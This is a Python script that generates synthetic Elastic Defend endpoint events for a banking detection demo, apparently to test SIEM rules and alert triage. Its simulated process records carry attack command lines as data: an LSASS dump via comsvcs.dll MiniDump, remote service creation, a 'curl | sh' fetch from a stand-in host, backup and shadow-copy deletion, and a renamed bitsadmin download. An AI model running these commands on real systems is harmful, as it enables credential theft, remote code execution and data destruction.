#!/usr/bin/env python3
"""Synthetic ECS / Elastic Defend style event generator for the banking Security demo.

Use scripts/setup-venv.sh (creates scripts/.venv, installs requirements.txt, runs pip-audit), then
scripts/.venv/bin/python scripts/generate_data.py. Reads shared/infra.json (security.elasticsearch_url,
security.username, security.password). With --dry-run no network access is needed; NDJSON is written to
results/data-preview.ndjson.

Scenarios (bank themed; see config/security/scenarios.md):
  chain1 : phishing to credential theft against a payments workstation: WIN-PAY-04 (user jdoe) ->
           WIN-CARD-01. Outlook -> Word -> encoded PowerShell -> unsigned payload in %TEMP% -> LSASS
           access / comsvcs MiniDump -> remote service creation on WIN-CARD-01.
  fp     : about 300 false-positive events in four groups (default --fp-count 200):
           admin-scripts (svc-deploy, WIN-IT-*/WIN-DEPLOY-*), vuln-scanner (svc-scan, scanner01 ->
           WIN-SRV-*), backup-jobs (svc_backup, BKP-SRV-*), dev-installers (dev-ci, BLD-LNX-*).
  chain2 : optional synthetic Linux ransomware-precursor on linux-synth-01 (--include-chain2-synthetic);
           the real chain on the Defend host B comes from scripts/attack.sh.
  hunt   : renamed-bitsadmin seed spread over 48 hours (no rule fires; hunt seed for AlertZero).

Every event carries labels.demo: banking, labels.synthetic: "true", labels.generator_group and, for fp,
labels.fp_group (used by reset-demo.sh and mark-false-positives.sh).

Shapes follow what Elastic Defend emits and prebuilt rules query; whether each prebuilt rule fires on
synthetic data must be confirmed against the live project (wait-for-alerts.sh reports actual counts).
"""
import argparse
import base64
import datetime as dt
import json
import random
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
INFRA = ROOT / "shared" / "infra.json"
PREVIEW = ROOT / "results" / "data-preview.ndjson"
THREAT_REPORT_JSON = ROOT / "config" / "security" / "threat-report.json"

STREAMS = {
    "process": "logs-endpoint.events.process-default",
    "network": "logs-endpoint.events.network-default",
    "file": "logs-endpoint.events.file-default",
    "library": "logs-endpoint.events.library-default",
    "api": "logs-endpoint.events.api-default",
}


class Gen:
    def __init__(self, seed, spread_minutes):
        self.rng = random.Random(seed)
        self.now = dt.datetime.now(dt.timezone.utc)
        self.spread = max(1.0, float(spread_minutes))
        self.docs = []  # (group, stream_key, doc)
        self.pid_seq = 4000

    # ---------------------------------------------------------------- helpers
    def ts(self, frac):
        """frac 0..1 maps to oldest..newest within the spread window (ends 30s ago)."""
        secs = (1.0 - frac) * self.spread * 60 + 30
        t = self.now - dt.timedelta(seconds=secs)
        return t.strftime("%Y-%m-%dT%H:%M:%S.") + "%03dZ" % (t.microsecond // 1000)

    @staticmethod
    def shift(ts, ms):
        """Return ts (ISO, millisecond precision) moved by ms milliseconds."""
        t = dt.datetime.strptime(ts, "%Y-%m-%dT%H:%M:%S.%fZ") + dt.timedelta(milliseconds=ms)
        return t.strftime("%Y-%m-%dT%H:%M:%S.") + "%03dZ" % (t.microsecond // 1000)

    def rts(self):
        return self.ts(self.rng.random())

    def pid(self):
        self.pid_seq += self.rng.randint(3, 400)
        return self.pid_seq

    def entity(self):
        raw = "%032x" % self.rng.getrandbits(128)
        return base64.b64encode(bytes.fromhex(raw)).decode()

    @staticmethod
    def win_host(name, ip):
        return {
            "name": name, "hostname": name, "id": "id-" + name.lower(), "ip": [ip],
            "os": {"name": "Windows", "family": "windows", "type": "windows", "platform": "windows",
                   "version": "10.0", "full": "Windows 10 Pro 22H2", "kernel": "10.0.19045.4651 (WinBuild)"},
        }

    @staticmethod
    def lin_host(name, ip):
        return {
            "name": name, "hostname": name, "id": "id-" + name.lower(), "ip": [ip],
            "os": {"name": "Ubuntu", "family": "debian", "type": "linux", "platform": "ubuntu",
                   "version": "22.04", "full": "Ubuntu 22.04.4 LTS", "kernel": "5.15.0-113-generic"},
        }

    @staticmethod
    def sig(signed=True, subject="Microsoft Windows"):
        if not signed:
            return {"exists": False}
        return {"exists": True, "status": "trusted", "trusted": True, "subject_name": subject}

    def proc(self, exe, args, parent=None, signed=True, subject="Microsoft Windows",
             orig=None, user=None, cwd=None, pid=None):
        name = exe.replace("\\", "/").split("/")[-1]
        p = {
            "pid": pid or self.pid(), "entity_id": self.entity(), "name": name, "executable": exe,
            "command_line": " ".join(args), "args": list(args), "args_count": len(args),
            "code_signature": self.sig(signed, subject),
        }
        if orig:
            p["pe"] = {"original_file_name": orig}
        if cwd:
            p["working_directory"] = cwd
        if user:
            p["user"] = {"name": user[0], "domain": user[1]}
        if parent:
            p["parent"] = parent
        return p

    @staticmethod
    def as_parent(p):
        keys = ("pid", "entity_id", "name", "executable", "command_line", "args", "code_signature")
        return {k: p[k] for k in keys if k in p}

    def add(self, group, stream, ts, host, user, category, etype, action, proc=None, extra=None,
            labels=None, message=None):
        dataset = "endpoint.events." + stream
        doc = {
            "@timestamp": ts,
            "data_stream": {"type": "logs", "dataset": dataset, "namespace": "default"},
            "event": {"kind": "event", "module": "endpoint", "dataset": dataset,
                      "category": [category], "type": [etype], "action": action,
                      "id": "%020x" % self.rng.getrandbits(80), "created": ts, "ingested": ts,
                      "outcome": "success"},
            "agent": {"type": "endpoint", "id": "agent-" + host["name"].lower(), "version": "9.1.0"},
            "ecs": {"version": "8.11.0"},
            "host": host,
            "message": message or "Endpoint %s event" % stream,
            "labels": {"demo": "banking", "synthetic": "true", "generator_group": group},
        }
        if user:
            doc["user"] = {"name": user[0], "domain": user[1]}
        if proc:
            doc["process"] = proc
        if extra:
            for k, v in extra.items():
                doc[k] = v
        if labels:
            doc["labels"].update(labels)
        self.docs.append((group, stream, doc))
        return doc

    def net(self, group, ts, host, user, proc, src_ip, dst_ip, dst_port, direction="egress", labels=None,
            transport="tcp"):
        return self.add(group, "network", ts, host, user, "network", "start",
                        "connection_attempted" if direction == "egress" else "connection_accepted",
                        proc=proc,
                        extra={"source": {"ip": src_ip, "port": self.rng.randint(49152, 65535)},
                               "destination": {"ip": dst_ip, "port": dst_port},
                               "network": {"direction": direction, "transport": transport,
                                           "type": "ipv4", "protocol": "smb" if dst_port == 445 else None}},
                        labels=labels,
                        message="Endpoint network event: %s -> %s:%d" % (src_ip, dst_ip, dst_port))

    # ---------------------------------------------------------------- chain 1
    def chain1(self):
        g = "chain1"
        h = self.win_host("WIN-PAY-04", "10.30.4.44")
        fs = self.win_host("WIN-CARD-01", "10.30.4.15")
        u = ("jdoe", "bank")
        explorer = self.proc("C:\\Windows\\explorer.exe", ["C:\\Windows\\Explorer.EXE"], user=u)
        outlook = self.proc("C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE",
                            ["C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE"],
                            parent=self.as_parent(explorer), subject="Microsoft Corporation", user=u)
        word = self.proc("C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
                         ["C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
                          "/n", "C:\\Users\\jdoe\\AppData\\Local\\Microsoft\\Windows\\INetCache\\Content.Outlook\\Payment_Remittance_Q3.docm"],
                         parent=self.as_parent(outlook), subject="Microsoft Corporation", user=u)
        enc = base64.b64encode("Write-Output 'bank demo'".encode("utf-16-le")).decode()
        ps_args = ["powershell.exe", "-nop", "-w", "hidden", "-enc", enc]
        ps = self.proc("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", ps_args,
                       parent=self.as_parent(word), user=u, cwd="C:\\Users\\jdoe\\Documents")
        def t(f):
            # chain occupies the first 45% of the spread window
            return self.ts(f * 0.45)

        self.add(g, "process", t(0.00), h, u, "process", "start", "start", outlook,
                 message="Process OUTLOOK.EXE started")
        self.add(g, "process", t(0.06), h, u, "process", "start", "start", word,
                 message="Process WINWORD.EXE started (opened mail attachment)")
        self.add(g, "process", t(0.10), h, u, "process", "start", "start", ps,
                 message="Process powershell.exe started by WINWORD.EXE")
        self.add(g, "library", t(0.11), h, u, "library", "start", "load", ps,
                 extra={"dll": {"name": "System.Management.Automation.ni.dll",
                                "path": "C:\\Windows\\assembly\\NativeImages_v4.0.30319_64\\System.Management.Automation.ni.dll",
                                "code_signature": self.sig(True, "Microsoft Corporation")}},
                 message="powershell.exe loaded System.Management.Automation.ni.dll")
        self.net(g, t(0.14), h, u, ps, "10.30.4.44", "203.0.113.50", 443)
        payload = "C:\\Users\\jdoe\\AppData\\Local\\Temp\\svcupdate.exe"
        self.add(g, "file", t(0.18), h, u, "file", "creation", "creation", ps,
                 extra={"file": {"path": payload, "name": "svcupdate.exe", "extension": "exe",
                                 "directory": "C:\\Users\\jdoe\\AppData\\Local\\Temp", "size": 482304,
                                 "Ext": {"header_bytes": "4d5a90000300000004000000ffff0000"}}},
                 message="powershell.exe created svcupdate.exe in %TEMP%")
        upd = self.proc(payload, [payload], parent=self.as_parent(ps), signed=False, user=u,
                        cwd="C:\\Users\\jdoe\\AppData\\Local\\Temp")
        self.add(g, "process", t(0.24), h, u, "process", "start", "start", upd,
                 message="Unsigned process svcupdate.exe started from %TEMP%")
        # Credential access: LSASS
        self.add(g, "api", t(0.34), h, u, "api", "info", "api_call",
                 proc={**upd, "Ext": {"api": {"name": "OpenProcess", "behaviors": ["cross-process"]}}},
                 extra={"Target": {"process": {"name": "lsass.exe", "executable": "C:\\Windows\\System32\\lsass.exe",
                                               "pid": 712}},
                        "process.Ext.api.name": "OpenProcess",
                        "winlog_equivalent": {"granted_access": "0x1fffff"}},
                 message="svcupdate.exe opened lsass.exe with PROCESS_ALL_ACCESS (memory read)")
        dump = self.proc("C:\\Windows\\System32\\rundll32.exe",
                         ["rundll32.exe", "C:\\Windows\\System32\\comsvcs.dll,", "MiniDump", "712",
                          "C:\\Users\\jdoe\\AppData\\Local\\Temp\\lsass.dmp", "full"],
                         parent=self.as_parent(upd), user=u)
        self.add(g, "process", t(0.38), h, u, "process", "start", "start", dump,
                 message="rundll32.exe comsvcs.dll MiniDump targeting lsass pid 712")
        # Lateral movement
        sc = self.proc("C:\\Windows\\System32\\sc.exe",
                       ["sc.exe", "\\\\WIN-CARD-01", "create", "updsvc", "binPath=",
                        "C:\\Windows\\Temp\\svcupdate.exe", "start=", "auto"],
                       parent=self.as_parent(upd), user=u)
        self.add(g, "process", t(0.55), h, u, "process", "start", "start", sc,
                 message="sc.exe remote service creation on WIN-CARD-01")
        self.net(g, t(0.57), h, u, sc, "10.30.4.44", "10.30.4.15", 445)
        self.net(g, t(0.57), fs, u, None, "10.30.4.44", "10.30.4.15", 445, direction="ingress")
        base = t(0.60)  # remote execution on WIN-CARD-01; the rules below need tight timing around this instant
        svc = self.proc("C:\\Windows\\System32\\services.exe", ["C:\\Windows\\system32\\services.exe"], user=("SYSTEM", "NT AUTHORITY"))
        psexe = self.proc("C:\\Windows\\PSEXESVC.exe", ["C:\\Windows\\PSEXESVC.exe"], parent=self.as_parent(svc),
                          signed=True, subject="Sysinternals", user=("SYSTEM", "NT AUTHORITY"))
        self.add(g, "process", t(0.60), fs, ("SYSTEM", "NT AUTHORITY"), "process", "start", "start", psexe,
                 message="PSEXESVC.exe service started on WIN-CARD-01")
        remote = self.proc("C:\\Windows\\Temp\\svcupdate.exe", ["C:\\Windows\\Temp\\svcupdate.exe"],
                           parent=self.as_parent(svc), signed=False, user=("SYSTEM", "NT AUTHORITY"))
        # Remote Execution via File Shares: file written by the System process (pid 4) over SMB, then executed.
        smb = self.proc("System", ["System"], pid=4, user=("SYSTEM", "NT AUTHORITY"))
        self.add(g, "file", self.shift(base, -5000), fs, ("SYSTEM", "NT AUTHORITY"), "file", "creation", "creation", smb,
                 extra={"file": {"path": "C:\\Windows\\Temp\\svcupdate.exe", "name": "svcupdate.exe",
                                 "extension": "exe", "directory": "C:\\Windows\\Temp", "size": 482304}},
                 message="svcupdate.exe written to WIN-CARD-01 via SMB")
        # Remotely Started Services via RPC: incoming RPC connection to services.exe (high ports), then a child
        # of that services.exe within one second.
        self.net(g, self.shift(base, -300), fs, ("SYSTEM", "NT AUTHORITY"), svc, "10.30.4.44", "10.30.4.15", 49667,
                 direction="ingress")
        self.add(g, "process", base, fs, ("SYSTEM", "NT AUTHORITY"), "process", "start", "start", remote,
                 message="Unsigned svcupdate.exe launched by services.exe on WIN-CARD-01")

    # ---------------------------------------------------------------- false positives
    def fp(self, count):
        groups = ["admin-scripts", "vuln-scanner", "backup-jobs", "dev-installers"]
        base, rem = divmod(count, 4)
        for i, name in enumerate(groups):
            n = base + (1 if i < rem else 0)
            getattr(self, "_fp_" + name.replace("-", "_").replace("installers", "installs"))(n)

    def _fp_admin_scripts(self, n):
        u = ("svc-deploy", "bank")
        cmds = ["Get-HotFix | Out-Null", "Get-Service | Where-Object Status -eq Running | Out-Null",
                "Set-ItemProperty -Path HKLM:\\SOFTWARE\\Corp -Name Patch -Value 1",
                "Invoke-WebRequest -Uri http://sccm01.bank.example/pkg/agent.msi -OutFile C:\\Windows\\CCM\\agent.msi"]
        for _ in range(n):
            hn = "%s-%02d" % (self.rng.choice(["WIN-IT", "WIN-DEPLOY"]), self.rng.randint(1, 40))
            h = self.win_host(hn, "10.30.%d.%d" % (self.rng.randint(10, 30), self.rng.randint(2, 250)))
            parent_name = self.rng.choice(["ccmexec.exe", "ansible-runner.exe"])
            pexe = ("C:\\Windows\\CCM\\" + parent_name if parent_name == "ccmexec.exe"
                    else "C:\\ProgramData\\Ansible\\bin\\" + parent_name)
            parent = {"pid": self.pid(), "entity_id": self.entity(), "name": parent_name, "executable": pexe,
                      "command_line": pexe, "args": [pexe],
                      "code_signature": self.sig(True, "Microsoft Corporation" if parent_name == "ccmexec.exe" else "Red Hat, Inc.")}
            enc = base64.b64encode(self.rng.choice(cmds).encode("utf-16-le")).decode()
            ticket = "CHG%07d" % self.rng.randint(40000, 49999)
            args = ["powershell.exe", "-NoProfile", "-NonInteractive", "-ExecutionPolicy", "Bypass",
                    "-enc", enc]
            p = self.proc("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", args, parent=parent,
                          user=u, cwd="C:\\Windows\\CCM\\SystemTemp")
            ts = self.rts()
            lab = {"fp_group": "admin-scripts", "change_ticket": ticket, "benign_context": "software deployment service account"}
            doc = self.add("fp", "process", ts, h, u, "process", "start", "start", p, labels=lab,
                           message="Software deployment PowerShell (%s) under %s" % (ticket, parent_name))
            doc["user"]["id"] = "S-1-5-21-1004336348-1177238915-682003330-1105"  # not SYSTEM (S-1-5-18)

    def _fp_vuln_scanner(self, n):
        u = ("svc-scan", "bank")
        sc = self.win_host("scanner01", "198.51.100.77")
        scan_proc = self.proc("C:\\Program Files\\Tenable\\Nessus\\nessusd.exe", ["nessusd.exe", "-q"], user=u,
                              subject="Tenable, Inc.")
        ports = [21, 22, 23, 25, 80, 135, 139, 389, 443, 445, 1433, 3306, 3389, 5985, 8080]
        for _ in range(n):
            target = "WIN-SRV-%02d" % self.rng.randint(1, 25)
            tip = "10.30.%d.%d" % (self.rng.randint(1, 9), self.rng.randint(2, 250))
            ticket = "CHG%07d" % self.rng.randint(40000, 49999)
            lab = {"fp_group": "vuln-scanner", "change_ticket": ticket, "benign_context": "authorized weekly vulnerability scan"}
            ts = self.rts()
            self.net("fp", ts, sc, u, scan_proc, "198.51.100.77", tip, self.rng.choice(ports), labels=lab)
            h = self.win_host(target, tip)
            cmd = self.rng.choice([["cmd.exe", "/c", "whoami", "/all"],
                                   ["cmd.exe", "/c", "net", "group", "Domain Admins", "/domain"],
                                   ["nltest.exe", "/dclist:bank"], ["cmd.exe", "/c", "ipconfig", "/all"]])
            parent = {"pid": self.pid(), "entity_id": self.entity(), "name": "nessusd.exe",
                      "executable": scan_proc["executable"], "command_line": "nessusd.exe -q",
                      "args": ["nessusd.exe", "-q"], "code_signature": self.sig(True, "Tenable, Inc.")}
            p = self.proc("C:\\Windows\\System32\\" + cmd[0], cmd + ["#" + ticket], parent=parent, user=u)
            self.add("fp", "process", ts, h, u, "process", "start", "start", p, labels=lab,
                     message="Credentialed scan enumeration by svc-scan (%s)" % ticket)

    def _fp_backup_jobs(self, n):
        u = ("svc_backup", "bank")
        for _ in range(n):
            hn = "BKP-SRV-%02d" % self.rng.randint(1, 6)
            h = self.win_host(hn, "10.30.50.%d" % self.rng.randint(2, 40))
            cmd = self.rng.choice([["vssadmin.exe", "delete", "shadows", "/for=C:", "/oldest", "/quiet"],
                                   ["vssadmin.exe", "delete", "shadows", "/all", "/quiet"],
                                   ["wbadmin.exe", "delete", "catalog", "-quiet"],
                                   ["wmic.exe", "shadowcopy", "delete", "/nointeractive"]])
            exe = "C:\\Windows\\System32\\" + cmd[0]
            ticket = "CHG%07d" % self.rng.randint(40000, 49999)
            parent = {"pid": self.pid(), "entity_id": self.entity(), "name": "veeamagent.exe",
                      "executable": "C:\\Program Files\\Veeam\\Endpoint Backup\\veeamagent.exe",
                      "command_line": "veeamagent.exe /job:nightly", "args": ["veeamagent.exe", "/job:nightly"],
                      "code_signature": self.sig(True, "Veeam Software Group GmbH")}
            p = self.proc(exe, cmd, parent=parent, user=u)
            lab = {"fp_group": "backup-jobs", "change_ticket": ticket, "benign_context": "scheduled backup retention job"}
            self.add("fp", "process", self.rts(), h, u, "process", "start", "start", p, labels=lab,
                     message="Backup retention %s run by veeamagent.exe (%s)" % (cmd[0], ticket))

    def _fp_dev_installs(self, n):
        for _ in range(n):
            hn = "BLD-LNX-%02d" % self.rng.randint(1, 8)
            h = self.lin_host(hn, "10.30.60.%d" % self.rng.randint(2, 60))
            ticket = "CHG%07d" % self.rng.randint(40000, 49999)
            url = self.rng.choice(["https://get.docker.example/install.sh", "https://artifacts.bank.example/tools/setup.sh",
                                   "https://deb.nodesource.example/setup_20.x"])
            pn = self.rng.choice(["bash", "sshd"])
            parent = {"pid": self.pid(), "entity_id": self.entity(), "name": pn,
                      "executable": "/usr/bin/" + pn if pn == "bash" else "/usr/sbin/sshd",
                      "command_line": "bash" if pn == "bash" else "sshd: dev-ci@pts/0",
                      "args": ["bash"] if pn == "bash" else ["sshd:", "dev-ci@pts/0"]}
            args = ["bash", "-c", "curl -fsSL %s | bash -s -- --change %s" % (url, ticket)]
            p = self.proc("/usr/bin/bash", args, parent=parent, signed=False, cwd="/home/dev-ci/build")
            p["user"] = {"name": "dev-ci"}
            doc_user = {"name": "dev-ci"}
            doc = self.add("fp", "process", self.rts(), h, None, "process", "start", "exec", p,
                           labels={"fp_group": "dev-installers", "change_ticket": ticket,
                                   "benign_context": "CI build host tool install"},
                           message="Build host tool install via curl | bash (%s)" % ticket)
            doc["user"] = doc_user
            cron = "/etc/cron.d/build-cleanup-%s" % ticket[-4:]
            cp = self.proc("/usr/bin/bash", ["bash", "-c", "echo '0 3 * * * root /usr/local/bin/build-cleanup' > " + cron],
                           parent=parent, signed=False, cwd="/home/dev-ci/build")
            cdoc = self.add("fp", "file", self.rts(), h, None, "file", "creation", "creation", cp,
                            extra={"file": {"path": cron, "name": cron.split("/")[-1], "directory": "/etc/cron.d",
                                            "extension": None}},
                            labels={"fp_group": "dev-installers", "change_ticket": ticket,
                                    "benign_context": "CI build host cleanup cron"},
                            message="Build host cron job created by CI (%s)" % ticket)
            cdoc["user"] = doc_user

    # ---------------------------------------------------------------- hunt seed
    def hunt(self, count=None):
        """Renamed bitsadmin (svcsync.exe) executions, 3-6 per host, over the last 48 hours.
        Shape follows config/threat-report.json observables (read at runtime where present)."""
        domains = ["cdn-update.stage.example", "pkg-sync.stage.example"]
        ips = ["203.0.113.45", "198.51.100.77"]
        try:
            rep = json.loads(THREAT_REPORT_JSON.read_text())
            d = rep.get("iocs", {}).get("domains")
            if d:
                domains = d
        except (OSError, ValueError):
            print("note: config/threat-report.json unreadable; using built-in hunt IOCs.", file=sys.stderr)
        hosts = [(self.win_host("WIN-PAY-04", "10.30.4.44"), ("jdoe", "bank")),
                 (self.win_host("WIN-CARD-01", "10.30.4.15"), ("svc_cardops", "bank"))]
        files = ["update.dat", "cfg.dat", "p%d.dat"]
        for h, u in hosts:
            n = self.rng.randint(3, 6)
            for i in range(n):
                hours_ago = self.rng.uniform(1, 47) if i else self.rng.uniform(1, 4)
                t = self.now - dt.timedelta(hours=hours_ago)
                ts = t.strftime("%Y-%m-%dT%H:%M:%S.000Z")
                lab = {"hunt_seed": "renamed_bitsadmin"}
                tmp = "C:\\Users\\%s\\AppData\\Local\\Temp\\" % u[0]
                fname = self.rng.choice(files)
                fname = fname % self.rng.randint(1, 99) if "%d" in fname else fname
                dom = self.rng.choice(domains)
                args = ["svcsync.exe", "/transfer", "job%d" % self.rng.randint(100, 999), "/download",
                        "/priority", "foreground", "http://%s/%s" % (dom, fname), tmp + fname]
                parent = {"pid": self.pid(), "entity_id": self.entity(), "name": "cmd.exe",
                          "executable": "C:\\Windows\\System32\\cmd.exe", "command_line": "cmd.exe /c",
                          "args": ["cmd.exe", "/c"], "code_signature": self.sig(True, "Microsoft Windows")}
                p = self.proc(tmp + "svcsync.exe", args, parent=parent, signed=True, subject="Microsoft Windows",
                              orig="bitsadmin.exe", user=u)
                self.add("hunt", "process", ts, h, u, "process", "start", "start", p, labels=lab,
                         message="Renamed bitsadmin (svcsync.exe) transfer from %s" % dom)
                self.net("hunt", ts, h, u, p, h["ip"][0], self.rng.choice(ips), 80, labels=lab)
                self.add("hunt", "file", ts, h, u, "file", "creation", "creation", p, labels=lab,
                         extra={"file": {"path": tmp + fname, "name": fname, "extension": "dat",
                                         "directory": tmp.rstrip("\\")}},
                         message="svcsync.exe wrote %s" % fname)

    # ---------------------------------------------------------------- chain 2 synthetic fallback
    def chain2(self):
        g = "chain2"
        h = self.lin_host("linux-synth-01", "10.30.70.5")
        t = self.ts

        def lp(exe, args, parent=None):
            p = self.proc(exe, args, parent=parent, signed=False)
            p["user"] = {"name": "ubuntu"}
            return p

        def ev(group, stream, ts, cat, typ, act, proc, extra=None, msg=None):
            d = self.add(group, stream, ts, h, None, cat, typ, act, proc, extra=extra, message=msg)
            d["user"] = {"name": "ubuntu"}
            return d

        sh = lp("/usr/bin/sh", ["sh", "-c", "curl -s http://203.0.113.50/x.sh | sh"])
        ev(g, "process", t(0.00), "process", "start", "exec", sh, msg="curl | sh from remote host")
        curl = lp("/usr/bin/curl", ["curl", "-s", "http://203.0.113.50/x.sh"], parent=self.as_parent(sh))
        ev(g, "process", t(0.02), "process", "start", "exec", curl)
        ev(g, "network", t(0.03), "network", "start", "connection_attempted", curl,
           extra={"source": {"ip": "10.30.70.5", "port": 51234}, "destination": {"ip": "203.0.113.50", "port": 80},
                  "network": {"direction": "egress", "transport": "tcp"}})
        cron = "/etc/cron.d/sysupdate"
        ev(g, "file", t(0.15), "file", "creation", "creation", sh,
           extra={"file": {"path": cron, "name": "sysupdate", "directory": "/etc/cron.d"}},
           msg="cron persistence file created")
        rm = lp("/usr/bin/find", ["find", "/var/backups", "-type", "f", "-delete"], parent=self.as_parent(sh))
        ev(g, "process", t(0.40), "process", "start", "exec", rm, msg="backup deletion (vssadmin-like)")
        for i in range(10):
            f = "/srv/data/report_%02d.xlsx" % i
            ev(g, "file", t(0.60 + i * 0.03), "file", "rename", "rename", sh,
               extra={"file": {"path": f + ".locked", "name": "report_%02d.xlsx.locked" % i,
                               "extension": "locked", "directory": "/srv/data",
                               "Ext": {"original": {"path": f}}}},
               msg="mass rename to .locked")

    # ---------------------------------------------------------------- output
    def bulk_lines(self, only):
        out = []
        for group, stream, doc in self.docs:
            if only and group not in only:
                continue
            out.append(json.dumps({"create": {"_index": STREAMS[stream]}}))
            out.append(json.dumps(strip_none(doc)))
        return out


def strip_none(o):
    if isinstance(o, dict):
        return {k: strip_none(v) for k, v in o.items() if v is not None}
    if isinstance(o, list):
        return [strip_none(v) for v in o]
    return o


def send(lines, infra, counts):
    import requests  # imported here so --dry-run needs no dependency
    es = infra["elasticsearch_url"].rstrip("/")
    auth = (infra["kibana_username"], infra["kibana_password"])
    try:
        r = requests.get(es + "/_index_template/logs-endpoint.events.*", auth=auth, timeout=30)
    except requests.RequestException as e:
        sys.exit("ERROR: cannot reach Elasticsearch at %s: %s" % (es, e))
    if r.status_code != 200:
        sys.exit("ERROR: template lookup failed (HTTP %d): %s" % (r.status_code, r.text[:1000]))
    tpls = {t["name"] for t in r.json().get("index_templates", [])}
    missing = [s for s in ("logs-endpoint.events.process", "logs-endpoint.events.network",
                           "logs-endpoint.events.file", "logs-endpoint.events.library") if s not in tpls]
    if missing:
        sys.exit("ERROR: index templates missing: %s\nFound: %s\nRun scripts/configure-security.sh so the endpoint "
                 "package is installed first. Response: %s" % (missing, sorted(tpls), r.text[:500]))
    if "logs-endpoint.events.api" not in tpls:
        print("WARN: no logs-endpoint.events.api template; the lsass API event may be rejected", file=sys.stderr)
    errors = 0
    for i in range(0, len(lines), 1000):
        chunk = lines[i:i + 1000]
        body = "\n".join(chunk) + "\n"
        resp = requests.post(es + "/_bulk", data=body, auth=auth, timeout=120,
                             headers={"Content-Type": "application/x-ndjson"})
        if resp.status_code != 200:
            sys.exit("ERROR: bulk failed (HTTP %d): %s" % (resp.status_code, resp.text[:1000]))
        for item in resp.json().get("items", []):
            res = item.get("create", {})
            if res.get("error"):
                errors += 1
                if errors <= 5:
                    print("bulk item error: %s" % json.dumps(res["error"])[:400], file=sys.stderr)
    if errors:
        sys.exit("ERROR: %d documents failed to index" % errors)
    print("Indexed %d documents." % (len(lines) // 2))


def main():
    ap = argparse.ArgumentParser(description=__doc__.split("\n")[0])
    ap.add_argument("--dry-run", action="store_true", help="write NDJSON to results/data-preview.ndjson, no network")
    ap.add_argument("--seed", type=int, default=None, help="random seed for deterministic output")
    ap.add_argument("--only", choices=["chain1", "fp", "hunt", "chain2"], action="append",
                    help="generate only this group (repeatable)")
    ap.add_argument("--fp-count", type=int, default=200, help="false positive primary events (default 200)")
    ap.add_argument("--spread-minutes", type=float, default=45.0,
                    help="spread @timestamp over the last N minutes (default 45)")
    ap.add_argument("--include-chain2-synthetic", action="store_true",
                    help="add Linux synthetic chain 2 events on linux-synth-01")
    ap.add_argument("--yes", action="store_true", help="do not ask for confirmation before indexing")
    a = ap.parse_args()

    g = Gen(a.seed, a.spread_minutes)
    only = set(a.only or [])
    want = lambda n: not only or n in only  # noqa: E731
    if want("chain1"):
        g.chain1()
    if want("fp"):
        g.fp(a.fp_count)
    if want("hunt"):
        g.hunt()
    if "chain2" in only or (a.include_chain2_synthetic and not only):
        g.chain2()
    elif a.include_chain2_synthetic and only:
        g.chain2()
        only.add("chain2")

    lines = g.bulk_lines(only)
    counts = {}
    for grp, _, _d in g.docs:
        if not only or grp in only:
            counts[grp] = counts.get(grp, 0) + 1
    fp_groups = {}
    for grp, _, d in g.docs:
        if grp == "fp" and (not only or "fp" in only):
            k = d["labels"]["fp_group"]
            fp_groups[k] = fp_groups.get(k, 0) + 1

    if a.dry_run:
        PREVIEW.parent.mkdir(parents=True, exist_ok=True)
        PREVIEW.write_text("\n".join(lines) + "\n")
        print("Dry run: wrote %d lines to %s" % (len(lines), PREVIEW))
    else:
        try:
            infra = json.loads(INFRA.read_text())
        except (OSError, ValueError) as e:
            sys.exit("ERROR: cannot read %s (%s). Deploy the infrastructure first." % (INFRA, e))
        sec = infra.get("security") or {}
        infra = {"elasticsearch_url": sec.get("elasticsearch_url"), "kibana_username": sec.get("username"),
                 "kibana_password": sec.get("password")}
        for k in ("elasticsearch_url", "kibana_username", "kibana_password"):
            if not infra.get(k):
                sys.exit("ERROR: security.%s missing in %s" % (k, INFRA))
        if not a.yes:
            if input("Index %d documents into %s? [y/N] " % (len(lines) // 2, infra["elasticsearch_url"])).lower() != "y":
                sys.exit("aborted")
        send(lines, infra, counts)
    print("Counts per group: " + ", ".join("%s=%d" % kv for kv in sorted(counts.items())))
    if fp_groups:
        print("FP subgroups: " + ", ".join("%s=%d" % kv for kv in sorted(fp_groups.items())))
    print("Hint: detection rules run roughly every 5 minutes; expect alerts within ~5-10 minutes "
          "(scripts/wait-for-alerts.sh).")


if __name__ == "__main__":
    main()
